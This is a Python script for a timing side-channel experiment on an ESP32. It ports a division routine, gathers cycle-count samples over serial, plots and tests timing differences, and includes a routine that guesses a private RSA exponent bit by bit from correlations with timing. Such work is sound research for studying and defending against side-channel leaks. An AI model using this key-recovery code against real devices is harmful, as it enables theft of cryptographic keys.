import argparse 
import re
import numpy
import matplotlib.pyplot as plt
from scipy import stats

MASK32 = 0xFFFFFFFF

def lzcount32(x):
    if x == 0:
        return 32
    return 32 - x.bit_length()

def umoddi3(num_lo, num_hi, divisor):
    assert num_hi < divisor
    corrections = 0

    s = lzcount32(divisor)
    v = divisor
    u1, u0 = num_hi, num_lo
    if s != 0:
        v = (v << s) & MASK32
        u1 = ((u0 >> (32 - s)) | (u1 << s)) & MASK32
        u0 = (u0 << s) & MASK32

    v_hi = v >> 16
    v_lo = v & 0xffff

    q1_est = u1 // v_hi
    rhat = (q1_est * v_lo) & MASK32
    mid = ((u1 % v_hi) << 16 | (u0 >> 16)) & MASK32

    if mid < rhat:
        mid = (mid + v) & MASK32
        corrections += 1
        if v <= mid and mid < rhat:
            mid = (mid + v) & MASK32
            corrections += 1

    diff = (mid - rhat) & MASK32
    q2_est = diff // v_hi
    rhat2 = (q2_est * v_lo) & MASK32
    low = (((diff % v_hi) << 16) | (u0 & 0xffff)) & MASK32

    if low < rhat2:
        low = (low + v) & MASK32
        corrections += 1
        if v <= low and low < rhat2:
            low = (low + v) & MASK32
            corrections += 1

    remainder = (low - rhat2) & MASK32
    remainder >>= s
    return remainder, corrections

def selftest(n, trials=20000):
    import random
    bad = 0
    for _ in range(trials):
        a = random.randint(0, n - 1)
        b = random.randint(0, n - 1)
        p = a * b
        got, _ = umoddi3(p & MASK32, p >> 32, n)
        want = p % n
        if got != want:
            bad += 1
            if bad <= 5:
                print(f"MISMATCH a={a} b={b} got={got} want={want}")
    print(f"{trials - bad}/{trials} matched")

def parse(text):
    low = re.search(r"START LOW\s*(.*?)\s*END LOW", text, re.S)
    high = re.search(r"START HIGH\s*(.*?)\s*END HIGH", text, re.S)

    lowArr = numpy.array([int(x) for x in re.findall(r"\b\d+\b", low.group(1))])
    highArr = numpy.array([int(x) for x in re.findall(r"\b\d+\b", high.group(1))])

    return lowArr, highArr

def parseRSA(text):
    block = re.search(r"START\s*(.*?)\s*END", text, re.S)
    ciphers = []
    times = []
    for line in block.group(1).splitlines():
        line = line.strip()
        if not line:
            continue
        nums = [int(x) for x in line.split(",")]
        ciphers.append(nums[0])
        times.append(numpy.mean(nums[1:]))  
    return ciphers, numpy.array(times)

def rdSerial(port, baud, time = 10.0):
    import serial
    lines = []
    seen = False

    with serial.Serial(port, baud, timeout=time) as s:
        s.write(b"r\n")
        while not seen:
            raw = s.readline()
            line = raw.decode(errors="replace").strip()
            if line:
                lines.append(line)
            if line == "END HIGH" or line == "END":
                seen = True
    return "\n".join(lines)

def plotthisnow(lows, highs, out):
    fig, axes = plt.subplots(1, 2, figsize=(11, 4.2))

    axes[0].hist(lows, bins=25, alpha=0.75, label="LOW (0x0001)")
    axes[0].hist(highs, bins=25, alpha=0.75, label="HIGH (0xFFFF)")
    axes[0].set_title("Cycle Count Histograms")
    axes[0].set_xlabel("Cycles (ESP.getCycleCount)")
    axes[0].set_ylabel("Count")
    axes[0].legend()

    axes[1].boxplot([lows, highs], tick_labels=["LOW (0x0001)", "HIGH (0xFFFF)"])
    axes[1].set_title("Distribution Spread (Median & IQR)")
    axes[1].set_ylabel("Cycles")

    plt.tight_layout()
    plt.savefig(out, dpi=150)
    print(f"Saved plot to: {out}")


def recoverD(n, ciphers, times, nbits, true_d=None):
    known = []
    for i in range(nbits):
        r_by_guess = {}
        for guess in (0, 1):
            cost = []
            for c in ciphers:
                res, cur = 1, c % n
                for b in known:
                    if b:
                        res = (res * cur) % n
                    cur = (cur * cur) % n
                p_sq = cur * cur
                _, cst = umoddi3(p_sq & MASK32, p_sq >> 32, n)
                if guess:
                    p_mul = res * cur
                    _, c_mul = umoddi3(p_mul & MASK32, p_mul >> 32, n)
                    cst += c_mul
                cost.append(cst)
            cost = numpy.array(cost)
            r, _ = stats.pearsonr(cost, times)
            r_by_guess[guess] = abs(r)

        r0, r1 = r_by_guess[0], r_by_guess[1]
        if numpy.isnan(r0) and numpy.isnan(r1):
            print(f"bit {i}: UNDEFINED - cost was identical for every cipher, "
                  f"this predictor can't see anything here. stopping.")
            break
        best_bit = 0 if r0 >= r1 else 1
        gap = abs(r0 - r1)
        known.append(best_bit)

        check = ""
        if true_d is not None:
            check = "  ok" if ((true_d >> i) & 1) == best_bit else "  WRONG"
        flag = "  <- no real separation, this is a guess" if gap < 0.02 else ""
        print(f"bit {i}: {best_bit}  (r0={r0:.3f} r1={r1:.3f}){check}{flag}")
    d = sum(b << i for i, b in enumerate(known))
    return d


def main():
    parser = argparse.ArgumentParser(description="Analyze ESP32 timing side-channel samples.")
    parser.add_argument("--file", type=str, help="Path to saved Serial Monitor text log")
    parser.add_argument("--port", type=str, default="COM15", help="Serial port (default: COM15)")
    parser.add_argument("--baud", type=int, default=115200, help="Baud rate (default: 115200)")
    parser.add_argument("--out", type=str, default="step3_timing.png", help="Output plot filename")
    parser.add_argument("--mode", type=str, default="lowhigh", choices=["lowhigh", "rsa", "check"],
                         help="lowhigh = old LOW/HIGH test, rsa = fixed-d varying-cipher test, "
                              "check = does cipher value correlate with timing at all (no bit guessing)")
    parser.add_argument("--n", type=int, help="RSA modulus, needed for --mode rsa")
    parser.add_argument("--bits", type=int, default=16, help="how many exponent bits to recover")
    parser.add_argument("--true_d", type=int, default=None, help="known d, just to check the attack works")
    parser.add_argument("--selftest", action="store_true",
                         help="check the umoddi3 Python port against real (a*b)%n, then exit")
    args = parser.parse_args()

    if args.selftest:
        if not args.n:
            parser.error("--n is required for --selftest")
        selftest(args.n)
        return

    if args.file:
        with open(args.file, "r", encoding="utf-8", errors="replace") as f:
            text = f.read()
    else:
        text = rdSerial(args.port, args.baud)

    if args.mode == "lowhigh":
        lows, highs = parse(text)

        t_stat, p_val = stats.ttest_ind(lows, highs, equal_var=False)
        median_shift = numpy.median(highs) - numpy.median(lows)
        print(f"Median shift (HIGH - LOW): {median_shift:.1f} cycles")
        print(f"Welch's t-test: t = {t_stat:.4f}, p = {p_val:.3e}")

        plotthisnow(lows, highs, args.out)

    elif args.mode == "rsa":
        if not args.n:
            parser.error("--n is required for --mode rsa")
        ciphers, times = parseRSA(text)
        print(f"got {len(ciphers)} ciphertexts")
        d = recoverD(args.n, ciphers, times, args.bits, args.true_d)
        print(f"recovered d = {d}")

    else: 
        ciphers, times = parseRSA(text)
        print(f"got {len(ciphers)} ciphertexts")

        ciphers_arr = numpy.array(ciphers, dtype=float)
        r1, p1 = stats.pearsonr(ciphers_arr, times)
        print(f"corr(time, cipher value):       r={r1:.3f}  p={p1:.3g}")

        log_ciphers = numpy.log2(ciphers_arr)
        r2, p2 = stats.pearsonr(log_ciphers, times)
        print(f"corr(time, log2(cipher value)): r={r2:.3f}  p={p2:.3g}")

        best_r = max(abs(r1), abs(r2))
        best_p = p1 if abs(r1) >= abs(r2) else p2

        if best_p < 0.05:
            print("\nthere IS a value-dependent correlation - worth building a proper")
            print("predictor around log2(cipher) instead of bit_length() buckets.")
        elif best_r > 0.1:
            print(f"\nborderline: r={best_r:.2f} isn't negligible, but p={best_p:.3g} isn't")
            print("significant either with only 64 samples. this looks like NOT ENOUGH")
            print("DATA rather than NO EFFECT - try more ciphertexts before concluding")
            print("anything, instead of trusting this one small-n result either way.")
        else:
            print("\nno detectable correlation - the division/modulo step is likely")
            print("running in constant time regardless of operand VALUE here. the")
            print("leak you found earlier (LOW vs HIGH) is from the exponent's")
            print("Hamming weight (branch taken or not), not from operand magnitude.")


if __name__ == "__main__":
    main()
